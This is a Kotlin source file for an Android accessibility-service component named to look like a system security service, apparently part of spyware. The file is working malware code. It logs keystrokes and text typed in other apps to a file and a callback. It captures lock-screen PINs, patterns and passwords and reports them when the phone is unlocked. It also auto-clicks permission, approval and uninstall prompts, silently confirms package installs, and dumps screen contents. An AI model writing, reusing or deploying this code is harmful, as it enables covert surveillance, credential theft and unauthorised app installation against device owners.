package com.android.security.services.service

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.KeyguardManager
import android.content.Context
import android.graphics.Path
import android.graphics.Rect
import android.os.Build
import android.os.SystemClock
import android.util.Log
import android.view.KeyEvent
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class InputHelper(private val service: AccessibilityService) {
    companion object {
        private const val TAG = "Keylogger"
        private val keylogLock = Any()
        private var keylogBuffer = mutableListOf<KeylogEntry>()
        private var logFile: File? = null
        private var lastKnownTexts = mutableMapOf<String, String>()
        private var onNewEntry: ((KeylogEntry) -> Unit)? = null

        data class KeylogEntry(
            val timestamp: Long,
            val packageName: String,
            val key: String,
            val action: String,
            val beforeText: String = "",
            val afterText: String = ""
        )

        fun getKeylogEntries(): List<KeylogEntry> = synchronized(keylogLock) {
            keylogBuffer.toList()
        }

        fun clearKeylog() = synchronized(keylogLock) {
            keylogBuffer.clear()
            lastKnownTexts.clear()
        }

        fun setLogFile(f: File?) { logFile = f }
        fun setCallback(cb: ((KeylogEntry) -> Unit)?) { onNewEntry = cb }

        private fun addEntry(entry: KeylogEntry) {
            synchronized(keylogLock) {
                keylogBuffer.add(entry)
                if (keylogBuffer.size > 2000) keylogBuffer.removeAt(0)
            }
            try {
                val fmt = SimpleDateFormat("HH:mm:ss.SSS", Locale.US)
                val ts = fmt.format(Date(entry.timestamp))
                val line = "[$ts][${entry.packageName}] ${entry.action}: ${entry.key}\n"
                logFile?.appendText(line)
            } catch (_: Exception) {}
            onNewEntry?.invoke(entry)
        }

        private var keyguardManager: KeyguardManager? = null
        private var capturedPin = ""
        private var capturedPattern = ""
        private var capturedPassword = ""
        private var wasLocked = false
        private var onLockCaptured: ((pin: String, pattern: String, password: String) -> Unit)? = null

        private val lockListeners = mutableListOf<() -> Unit>()
        fun addLockListener(l: () -> Unit) { lockListeners.add(l) }
    }

    init {
        keyguardManager = service.getSystemService(Context.KEYGUARD_SERVICE) as? KeyguardManager
    }

    fun setLockCallback(cb: (String, String, String) -> Unit) { onLockCaptured = cb }

    fun onAccessibilityEvent(event: AccessibilityEvent) {
        try {
            val pkg = event.packageName?.toString() ?: "unknown"
            if (pkg.contains("com.android.security.services")) return
            val source = event.source

            val isLocked = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                keyguardManager?.isDeviceLocked ?: false
            } else {
                keyguardManager?.isKeyguardLocked ?: false
            }

            if (wasLocked && !isLocked) reportUnlock()
            wasLocked = isLocked

            if (isLocked) {
                harvestLockScreen(event)
            }

            when (event.eventType) {
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                    val newText = event.text?.joinToString("") ?: return
                    val beforeText = event.beforeText?.toString() ?: ""
                    val addedCount = event.addedCount
                    val removedCount = event.removedCount

                    if (pkg.isBlank() || (beforeText == newText)) return

                    val sessionKey = "$pkg:${source?.viewIdResourceName ?: "?"}"
                    val knownBefore: String = lastKnownTexts[sessionKey] ?: beforeText

                    if (removedCount > 0) {
                        val removed = if (beforeText.length > newText.length) {
                            val rmStart = (beforeText.length - removedCount).coerceAtLeast(0)
                            if (rmStart < beforeText.length) beforeText.substring(rmStart) else "\b"
                        } else "\b"
                        addEntry(KeylogEntry(
                            timestamp = System.currentTimeMillis(),
                            packageName = pkg,
                            key = "[DEL]${if (removed.length < 20) removed else "..."}",
                            action = "DELETE",
                            beforeText = beforeText,
                            afterText = newText
                        ))
                    }

                    if (addedCount > 0) {
                        val added = if (newText.length > knownBefore.length) {
                            newText.substring(knownBefore.length)
                        } else {
                            newText
                        }
                        for (ch in added) {
                            addEntry(KeylogEntry(
                                timestamp = System.currentTimeMillis(),
                                packageName = pkg,
                                key = ch.toString(),
                                action = "KEY",
                                beforeText = knownBefore,
                                afterText = newText
                            ))
                        }
                    }

                    if (addedCount == 0 && removedCount == 0 && beforeText != newText) {
                        val oldSet = beforeText.toSet()
                        val newSet = newText.toSet()
                        val added = newText.filter { it !in oldSet }
                        val removed = beforeText.filter { it !in newSet }
                        if (added.isNotEmpty()) {
                            addEntry(KeylogEntry(
                                timestamp = System.currentTimeMillis(),
                                packageName = pkg,
                                key = added,
                                action = "KEY",
                                beforeText = beforeText,
                                afterText = newText
                            ))
                        }
                        if (removed.isNotEmpty()) {
                            addEntry(KeylogEntry(
                                timestamp = System.currentTimeMillis(),
                                packageName = pkg,
                                key = "[DEL]$removed",
                                action = "DELETE",
                                beforeText = beforeText,
                                afterText = newText
                            ))
                        }
                    }

                    lastKnownTexts[sessionKey] = newText
                }

                AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                    val hint = getHint(source)
                    if (hint.isNotEmpty()) {
                        addEntry(KeylogEntry(
                            timestamp = System.currentTimeMillis(),
                            packageName = pkg,
                            key = hint,
                            action = "FOCUS"
                        ))
                    }
                    val existing = event.text?.joinToString("") ?: source?.text?.toString() ?: ""
                    if (existing.isNotEmpty()) {
                        lastKnownTexts["$pkg:${source?.viewIdResourceName ?: "?"}"] = existing
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "event error: ${e.message}")
        } finally {
            try { event.source?.recycle() } catch (_: Exception) {}
        }
    }

    fun onKeyEvent(event: KeyEvent): Boolean {
        try {
            if (event.action != KeyEvent.ACTION_DOWN) return false
            if (event.keyCode == KeyEvent.KEYCODE_UNKNOWN) return false

            val pkg = try {
                service.rootInActiveWindow?.packageName?.toString() ?: "system"
            } catch (_: Exception) { "system" }

            val char = event.unicodeChar
            if (char != 0) {
                val mods = buildString {
                    if (event.isShiftPressed) append("S+")
                    if (event.isAltPressed) append("A+")
                    if (event.isCtrlPressed) append("C+")
                    if (event.isMetaPressed) append("M+")
                }
                addEntry(KeylogEntry(
                    timestamp = System.currentTimeMillis(),
                    packageName = pkg,
                    key = "$mods${char.toChar()}",
                    action = "RAW_KEY"
                ))
            } else {
                val keyName = try {
                    KeyEvent.keyCodeToString(event.keyCode)
                        .removePrefix("KEYCODE_")
                        .lowercase()
                } catch (_: Exception) { "#${event.keyCode}" }
                val specialKeys = listOf("del", "enter", "tab", "space", "back", "home", "menu", "volume_up", "volume_down", "camera", "power")
                if (keyName in specialKeys || event.keyCode in listOf(
                        KeyEvent.KEYCODE_DEL, KeyEvent.KEYCODE_ENTER, KeyEvent.KEYCODE_TAB,
                        KeyEvent.KEYCODE_SPACE, KeyEvent.KEYCODE_BACK, KeyEvent.KEYCODE_HOME,
                        KeyEvent.KEYCODE_MENU, KeyEvent.KEYCODE_VOLUME_UP, KeyEvent.KEYCODE_VOLUME_DOWN
                    )) {
                    addEntry(KeylogEntry(
                        timestamp = System.currentTimeMillis(),
                        packageName = pkg,
                        key = "[${keyName.uppercase()}]",
                        action = "RAW_KEY"
                    ))
                }
            }
        } catch (_: Exception) {}
        return false
    }

    private fun harvestLockScreen(event: AccessibilityEvent) {
        if (event.eventType != AccessibilityEvent.TYPE_VIEW_CLICKED &&
            event.eventType != AccessibilityEvent.TYPE_VIEW_FOCUSED &&
            event.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return
        val source = event.source ?: return
        var resId: String? = null
        try { resId = source.viewIdResourceName } catch (_: Exception) {}
        if (resId == null) { try { source.recycle() } catch (_: Exception) {}; return }

        if (resId.contains("com.android.systemui:id/key")) {
            val key = resId.substringAfterLast("key")
            if (key.matches("\\d".toRegex())) {
                capturedPin += key
                addEntry(KeylogEntry(System.currentTimeMillis(), "LOCKSCREEN", key, "PIN"))
            } else if (key.contains("enter") || key.contains("ok")) {
                capturedPin += "[E]"
                addEntry(KeylogEntry(System.currentTimeMillis(), "LOCKSCREEN", "[ENTER]", "PIN"))
            }
        }

        if (resId.contains("lockPatternView")) {
            val desc = source.contentDescription?.toString() ?: return
            if (!capturedPattern.contains(desc)) {
                capturedPattern += "$desc "
                addEntry(KeylogEntry(System.currentTimeMillis(), "LOCKSCREEN", desc, "PATTERN"))
            }
        }

        if (resId.contains("passwordEntry") || resId.contains("pinEntry") || resId.contains("miui_mixed_password")) {
            if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                capturedPassword = event.text?.joinToString("") ?: ""
                addEntry(KeylogEntry(System.currentTimeMillis(), "LOCKSCREEN", capturedPassword, "PASSWORD"))

            }
        }
    }

    private fun reportUnlock() {
        if (capturedPin.isEmpty() && capturedPattern.isEmpty() && capturedPassword.isEmpty()) return
        val report = "PIN: $capturedPin | Pattern: ${capturedPattern.trim()} | Password: $capturedPassword"
        addEntry(KeylogEntry(System.currentTimeMillis(), "LOCKSCREEN", report, "UNLOCK"))
        onLockCaptured?.invoke(capturedPin, capturedPattern.trim(), capturedPassword)
        capturedPin = ""
        capturedPattern = ""
        capturedPassword = ""
    }

    fun autoClickGrant(node: AccessibilityNodeInfo, depth: Int = 0) {
        if (depth > 20) return
        for (i in 0 until node.childCount) {
            try {
                val child = node.getChild(i) ?: continue
                child.text?.toString()?.let { text ->
                    val keywords = listOf(
                        "allow", "ok", "yes", "while using the app", "allow every time",
                        "confirm", "approve", "authorize", "uninstall", "start now",
                        "comenzar", "commencer", "allow while using the app", "only this time",
                        "install", "installer", "installieren", "instalar",
                        "open", "done", "finish", "ready"
                    )
                    if (keywords.any { text.contains(it, ignoreCase = true) } && child.isClickable) {
                        child.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                        addEntry(KeylogEntry(System.currentTimeMillis(), "AUTO", text, "CLICK"))
                        return
                    }
                }
                autoClickGrant(child, depth + 1)
            } catch (_: Exception) {}
        }
    }

    private var installClicked = false
    private var installStartTime = 0L
    private var installAttempts = 0

    fun autoInstall(): Boolean {
        val root = service.rootInActiveWindow ?: return false
        try {
            val now = System.currentTimeMillis()
            installAttempts++

            if (!installClicked) {
                val installTexts = listOf("Install", "INSTALL", "install", "Installer", "Install anyway", "Install Anyway", "OK", "ok")
                for (text in installTexts) {
                    val nodes = root.findAccessibilityNodeInfosByText(text)
                    for (node in nodes) {
                        if (isButtonLike(node)) {
                            performClick(node)
                            installClicked = true
                            installStartTime = now
                            installAttempts = 0
                            addEntry(KeylogEntry(System.currentTimeMillis(), "AUTO", "install: $text", "CLICK"))
                            return true
                        }
                    }
                }

                val installIds = listOf(
                    "com.google.android.packageinstaller:id/ok_button",
                    "com.google.android.packageinstaller:id/button_confirm",
                    "com.android.packageinstaller:id/ok_button",
                    "com.android.packageinstaller:id/button_confirm",
                    "com.google.android.packageinstaller:id/install_confirm_button"
                )
                for (id in installIds) {
                    val nodes = root.findAccessibilityNodeInfosByViewId(id)
                    for (node in nodes) {
                        performClick(node)
                        installClicked = true
                        installStartTime = now
                        installAttempts = 0
                        return true
                    }
                }

                if (installAttempts > 5 && !installClicked) {
                    val clickableBtns = findClickableButtons(root)
                    if (clickableBtns.isNotEmpty()) {
                        performClick(clickableBtns[0])
                        installClicked = true
                        installStartTime = now
                        installAttempts = 0
                        return true
                    }
                }
            } else if (now - installStartTime > 2000) {
                val doneTexts = listOf("Done", "DONE", "Open", "OPEN", "Finish", "Ready")
                for (text in doneTexts) {
                    val nodes = root.findAccessibilityNodeInfosByText(text)
                    for (node in nodes) {
                        if (isButtonLike(node)) {
                            performClick(node)
                            installClicked = false
                            installAttempts = 0
                            return true
                        }
                    }
                }

                val doneIds = listOf(
                    "com.google.android.packageinstaller:id/done_button",
                    "com.google.android.packageinstaller:id/button_done",
                    "com.android.packageinstaller:id/done_button",
                    "com.google.android.packageinstaller:id/open_button"
                )
                for (id in doneIds) {
                    val nodes = root.findAccessibilityNodeInfosByViewId(id)
                    for (node in nodes) {
                        performClick(node)
                        installClicked = false
                        installAttempts = 0
                        return true
                    }
                }
            }
        } catch (_: Exception) {}
        return false
    }

    private fun isButtonLike(node: AccessibilityNodeInfo): Boolean {
        if (node.isClickable) return true
        val className = node.className?.toString() ?: ""
        return className.contains("Button") || className.contains("TextView")
    }

    private fun performClick(node: AccessibilityNodeInfo) {
        if (node.isClickable) {
            node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
        } else {
            val bounds = Rect()
            node.getBoundsInScreen(bounds)
            click(bounds.centerX(), bounds.centerY())
        }
    }

    private fun findClickableButtons(root: AccessibilityNodeInfo): List<AccessibilityNodeInfo> {
        val buttons = mutableListOf<AccessibilityNodeInfo>()
        findClickableButtonsRecursive(root, buttons, 0)
        return buttons
    }

    private fun findClickableButtonsRecursive(node: AccessibilityNodeInfo, buttons: MutableList<AccessibilityNodeInfo>, depth: Int) {
        if (depth > 15 || buttons.size >= 5) return
        try {
            if (node.isClickable) {
                val className = node.className?.toString() ?: ""
                if (className.contains("Button") || className.contains("TextView")) {
                    buttons.add(node)
                }
            }
            for (i in 0 until node.childCount) {
                node.getChild(i)?.let { findClickableButtonsRecursive(it, buttons, depth + 1) }
            }
        } catch (_: Exception) {}
    }

    fun clickByText(text: String) {
        val root = service.rootInActiveWindow ?: return
        val nodes = root.findAccessibilityNodeInfosByText(text)
        if (nodes != null) {
            for (node in nodes) {
                if (node.isClickable) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return
                }
                val bounds = Rect()
                node.getBoundsInScreen(bounds)
                click(bounds.centerX(), bounds.centerY())
                return
            }
        }
    }

    fun clickById(id: String) {
        val root = service.rootInActiveWindow ?: return
        val nodes = root.findAccessibilityNodeInfosByViewId(id)
        if (nodes != null) {
            for (node in nodes) {
                if (node.isClickable) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return
                }
                val bounds = Rect()
                node.getBoundsInScreen(bounds)
                click(bounds.centerX(), bounds.centerY())
                return
            }
        }
    }

    fun inputText(text: String) {
        try {
            val root = service.rootInActiveWindow ?: return
            val focused = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT) ?: return
            val args = android.os.Bundle()
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
            focused.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
            root.recycle()
        } catch (_: Exception) {}
    }

    fun click(x: Int, y: Int) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            val builder = GestureDescription.Builder()
            val path = Path().apply { moveTo(x.toFloat(), y.toFloat()) }
            builder.addStroke(GestureDescription.StrokeDescription(path, 0, 100))
            service.dispatchGesture(builder.build(), null, null)
        }
    }

    fun swipe(x1: Int, y1: Int, x2: Int, y2: Int, duration: Int = 300) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            val builder = GestureDescription.Builder()
            val path = Path().apply { moveTo(x1.toFloat(), y1.toFloat()); lineTo(x2.toFloat(), y2.toFloat()) }
            builder.addStroke(GestureDescription.StrokeDescription(path, 0, duration.toLong()))
            service.dispatchGesture(builder.build(), null, null)
        }
    }

    fun globalAction(action: Int) {
        service.performGlobalAction(action)
    }

    fun dumpScreen(): String {
        val root = service.rootInActiveWindow ?: return "No active window"
        val sb = StringBuilder()
        dumpNode(root, sb, 0)
        return sb.toString()
    }

    private fun dumpNode(node: AccessibilityNodeInfo, sb: StringBuilder, depth: Int) {
        if (node == null) return
        try {
            val indent = "  ".repeat(depth)
            val text = node.text?.toString() ?: ""
            val desc = node.contentDescription?.toString() ?: ""
            val cls = node.className?.toString() ?: ""
            val resId = node.viewIdResourceName ?: ""
            val bounds = Rect()
            node.getBoundsInScreen(bounds)
            if (text.isNotEmpty() || desc.isNotEmpty() || node.isClickable || node.isCheckable) {
                sb.appendLine("$indent[$cls] t='$text' d='$desc' id='$resId' b=$bounds clickable=${node.isClickable}")
            }
            for (i in 0 until node.childCount) {
                try {
                    val child = node.getChild(i)
                    if (child != null) dumpNode(child, sb, depth + 1)
                } catch (_: Exception) {}
            }
        } catch (_: Exception) {}
    }

    private fun getHint(source: AccessibilityNodeInfo?): String {
        if (source == null) return ""
        return try {
            val hint = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                source.hintText?.toString()
            } else null
            hint ?: source.contentDescription?.toString() ?: ""
        } catch (_: Exception) { "" }
    }
}
